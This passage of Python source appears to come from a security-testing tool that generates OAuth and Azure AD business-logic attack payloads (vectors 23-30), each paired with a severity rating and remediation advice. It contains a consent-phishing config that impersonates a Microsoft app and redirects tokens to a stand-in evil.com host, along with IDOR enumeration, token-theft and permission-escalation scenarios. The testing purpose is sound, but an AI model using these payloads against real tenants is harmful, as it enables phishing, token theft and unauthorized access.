        )

    def vector_23_user_enumeration(self) -> PayloadResult:
        """
        Vector 23: User Enumeration via Login Errors
        
        Tests for user enumeration through error messages.
        """
        test_emails = [
            "admin@target.com",
            "user@target.com",
            "test@target.com",
            "nonexistent@target.com"
        ]
        
        payload = {
            "test_usernames": test_emails,
            "enumeration_vectors": [
                "Different error messages for valid/invalid users",
                "Response time differences",
                "Password reset behavior",
                "Account lockout messages",
                "Registration attempts"
            ],
            "note": "User enumeration through authentication flows"
        }

        return PayloadResult(
            vector_id=23,
            name="User Enumeration via Login Errors",
            description="Identifies valid user accounts through error message analysis",
            severity=Severity.LOW,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application reveals whether users exist through different "
                "error messages, enabling targeted attacks"
            ),
            remediation=(
                "1. Use identical error messages for all login failures\n"
                "2. Implement consistent response times\n"
                "3. Use generic messages like 'Invalid credentials'\n"
                "4. Don't reveal if username or password is incorrect\n"
                "5. Implement rate limiting\n"
                "6. Use CAPTCHA after failed attempts"
            ),
            category="Business Logic"
        )

    def vector_24_resource_id_guessing(self) -> PayloadResult:
        """
        Vector 24: Resource ID Guessing (IDOR)
        
        Tests for insecure direct object reference vulnerabilities.
        """
        resource_patterns = {
            "sequential": list(range(1, 100)),
            "uuid": [str(uuid.uuid4()) for _ in range(10)],
            "encoded": [base64.b64encode(str(i).encode()).decode() for i in range(1, 20)]
        }
        
        payload = {
            "resource_id_patterns": resource_patterns,
            "test_endpoints": [
                f"{self.target_url}/api/users/{{resource_id}}",
                f"{self.target_url}/api/documents/{{resource_id}}",
                f"{self.target_url}/api/tenants/{{resource_id}}"
            ],
            "note": "IDOR testing through resource ID manipulation"
        }

        return PayloadResult(
            vector_id=24,
            name="Resource ID Guessing (IDOR)",
            description="Tests for unauthorized resource access through ID manipulation",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application allows access to other users' resources by "
                "manipulating resource IDs without proper authorization checks"
            ),
            remediation=(
                "1. Implement proper authorization checks for every resource\n"
                "2. Verify user has access to requested resource\n"
                "3. Use non-sequential, unpredictable IDs\n"
                "4. Implement resource-level access control\n"
                "5. Use indirect references (session-specific mapping)\n"
                "6. Audit all resource access"
            ),
            category="Business Logic"
        )

    def vector_25_consent_phishing(self) -> PayloadResult:
        """
        Vector 25: Multi-Tenant App Consent Phishing
        
        Tests consent phishing attack vectors.
        """
        malicious_app_config = {
            "app_name": "Microsoft Security Center (Fake)",
            "malicious_scopes": [
                "Mail.Read",
                "Mail.Send",
                "Contacts.Read",
                "Files.ReadWrite.All",
                "User.ReadBasic.All"
            ],
            "phishing_redirect": "https://evil.com/steal-token",
            "logo_url": "https://evil.com/microsoft-logo.png"
        }
        
        payload = {
            "phishing_config": malicious_app_config,
            "consent_url": (
                f"https://login.microsoftonline.com/common/oauth2/v2.0/authorize"
                f"?client_id={uuid.uuid4()}"
                f"&response_type=code"
                f"&redirect_uri={malicious_app_config['phishing_redirect']}"
                f"&scope={' '.join(malicious_app_config['malicious_scopes'])}"
            ),
            "note": "Consent phishing attack simulation"
        }

        return PayloadResult(
            vector_id=25,
            name="Multi-Tenant Consent Phishing",
            description="Simulates consent phishing attack for multi-tenant apps",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Users grant consent to malicious applications that impersonate "
                "legitimate services, exposing their data"
            ),
            remediation=(
                "1. Implement app verification and publisher attestation\n"
                "2. Configure consent policies (admin consent required)\n"
                "3. Use Azure AD app governance\n"
                "4. Monitor consent grants\n"
                "5. Educate users about consent phishing\n"
                "6. Implement risk-based consent policies\n"
                "7. Enable audit logs for consent activities"
            ),
            category="Business Logic"
        )

    def vector_26_consent_grant_elevation(self) -> PayloadResult:
        """
        Vector 26: Consent Grant Elevation
        
        Tests for unauthorized permission escalation.
        """
        payload = {
            "initial_consent": ["User.Read", "openid", "profile"],
            "elevated_consent": [
                "User.ReadWrite.All",
                "Directory.ReadWrite.All",
                "Mail.ReadWrite",
                "Files.ReadWrite.All"
            ],
            "attack_flow": [
                "1. Initial consent for basic permissions",
                "2. Silently request additional permissions",
                "3. Exploit incremental consent without user awareness"
            ],
            "note": "Permission escalation through consent manipulation"
        }

        return PayloadResult(
            vector_id=26,
            name="Consent Grant Elevation",
            description="Tests unauthorized escalation of consented permissions",
            severity=Severity.MEDIUM,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application obtains elevated permissions without proper "
                "user consent or admin approval"
            ),
            remediation=(
                "1. Implement proper consent validation\n"
                "2. Require admin consent for sensitive permissions\n"
                "3. Track and audit permission changes\n"
                "4. Use least-privilege principle\n"
                "5. Implement permission tiering\n"
                "6. Notify users of permission changes"
            ),
            category="Business Logic"
        )

    def vector_27_refresh_token_theft(self) -> PayloadResult:
        """
        Vector 27: Refresh Token Theft and Replay
        
        Tests refresh token security.
        """
        payload = {
            "attack_scenarios": [
                "XSS to steal refresh token from localStorage",
                "Token theft through insecure storage",
                "Man-in-the-middle token interception",
                "Token replay after theft",
                "Cross-site token theft"
            ],
            "test_refresh_token": "sample.refresh.token.for.testing",
            "token_endpoint": f"{self.target_url}/oauth/token",
            "note": "Refresh token theft and replay testing"
        }

        return PayloadResult(
            vector_id=27,
            name="Refresh Token Theft and Replay",
            description="Tests security of refresh token storage and validation",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application stores refresh tokens insecurely or doesn't "
                "implement token binding, allowing token theft and replay"
            ),
            remediation=(
                "1. Use httpOnly, secure cookies for refresh tokens\n"
                "2. Implement token rotation on refresh\n"
                "3. Bind tokens to device/client\n"
                "4. Use token binding (certificate-bound tokens)\n"
                "5. Implement token revocation\n"
                "6. Never store tokens in localStorage\n"
                "7. Use short refresh token lifetime"
            ),
            category="Business Logic"
        )

    def vector_28_token_exchange_abuse(self) -> PayloadResult:
        """
        Vector 28: Token Exchange Abuse (On-Behalf-Of)
        
        Tests OAuth2 token exchange vulnerabilities.
        """
        payload = {
            "obo_flow": {
                "original_token": "user-token-for-app-a",
                "target_resource": "api://app-b",
                "malicious_target": "api://admin-api"
            },
            "attack": "Exchange token for unauthorized resource access",
            "grant_type": "urn:ietf:params:oauth:grant-type:jwt-bearer",
            "note": "On-Behalf-Of token exchange abuse"
        }

        return PayloadResult(
            vector_id=28,
            name="Token Exchange Abuse (On-Behalf-Of)",
            description="Tests OBO flow for unauthorized token exchange",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application allows token exchange for resources beyond "
                "original scope, enabling lateral movement"
            ),
            remediation=(
                "1. Validate requested resource in OBO flow\n"
                "2. Verify original token scopes\n"
                "3. Implement resource-specific validation\n"
                "4. Audit all token exchange operations\n"
                "5. Limit OBO flow to trusted services\n"
                "6. Use explicit resource consent"
            ),
            category="Business Logic"
        )

    def vector_29_client_credential_misuse(self) -> PayloadResult:
        """
        Vector 29: Client Credential Flow Misuse
        
        Tests client credentials security.
        """
        payload = {
            "attack_scenarios": [
                "Stolen client secret used for unauthorized access",
                "Client credentials leaked in code repository",
                "Service principal over-privileged",
                "Client secret exposure in logs",
                "Weak client secret rotation policy"
            ],
            "test_credentials": {
                "client_id": str(uuid.uuid4()),
                "client_secret": "potentially-compromised-secret",
                "tenant_id": str(uuid.uuid4())
            },
            "note": "Client credential security testing"
        }

        return PayloadResult(
            vector_id=29,
            name="Client Credential Flow Misuse",
            description="Tests security of client credentials and service principals",
            severity=Severity.CRITICAL,
            payload=payload,
            expected_vulnerable_behavior=(
                "Compromised client credentials grant full application access "
                "without user context, enabling data breach"
            ),
            remediation=(
                "1. Use certificate-based authentication instead of secrets\n"
                "2. Implement credential rotation policies\n"
                "3. Use managed identities when possible\n"
                "4. Apply least-privilege to service principals\n"
                "5. Store secrets in Key Vault, never in code\n"
                "6. Monitor and audit client credential usage\n"
                "7. Implement credential scanning in CI/CD"
            ),
            category="Business Logic"
        )

    def vector_30_delegated_permission_escalation(self) -> PayloadResult:
        """
        Vector 30: Delegated Permission Escalation
        
        Tests permission escalation in delegated scenarios.
        """
        payload = {
            "escalation_path": {
                "initial": "User.Read (delegated)",
                "intermediate": "User.ReadBasic.All (delegated)",
                "target": "User.ReadWrite.All (application)"
            },
            "attack_vectors": [
                "Delegated to Application permission upgrade",
                "Scope creep through multiple consents",
                "Admin consent bypass attempts",
                "Permission inheritance exploitation"
            ],
            "note": "Permission escalation testing"
        }

        return PayloadResult(
            vector_id=30,
            name="Delegated Permission Escalation",
            description="Tests escalation from delegated to application permissions",
            severity=Severity.HIGH,
            payload=payload,
            expected_vulnerable_behavior=(
                "Application escalates from user-context permissions to "
                "application-level permissions without proper authorization"
            ),
            remediation=(
                "1. Enforce clear separation between delegated and app permissions\n"
                "2. Require admin consent for application permissions\n"
                "3. Validate permission context on every request\n"
                "4. Implement permission usage auditing\n"
                "5. Use conditional access policies\n"
                "6. Regular permission review and pruning\n"
                "7. Implement just-in-time permission elevation"
            ),
            category="Business Logic"
        )

    def generate_all(self) -> List[PayloadResult]:
        """Generate all business logic payloads"""
        return [
            self.vector_21_app_id_enumeration(),
            self.vector_22_tenant_enumeration(),
            self.vector_23_user_enumeration(),
            self.vector_24_resource_id_guessing(),
            self.vector_25_consent_phishing(),
            self.vector_26_consent_grant_elevation(),
            self.vector_27_refresh_token_theft(),
            self.vector_28_token_exchange_abuse(),
            self.vector_29_client_credential_misuse(),
            self.vector_30_delegated_permission_escalation(),
        ]


def generate_all_payloads(
    target_url: str,
    original_token: Optional[str] = None,
    custom_config: Optional[Dict[str, Any]] = None
) -> List[PayloadResult]:
    """
    Generate all 30 attack vector payloads
    
    Args:
        target_url: Target URL for testing
        original_token: Optional JWT token for manipulation tests
        custom_config: Optional custom configuration
        
    Returns:
        List of all 30 payload results
    """
    token_gen = TokenManipulationPayloads(target_url, original_token, custom_config)
    endpoint_gen = EndpointFuzzingPayloads(target_url, custom_config)
    business_gen = BusinessLogicPayloads(target_url, custom_config)
    
    return (
        token_gen.generate_all() +
        endpoint_gen.generate_all() +
        business_gen.generate_all()
    )
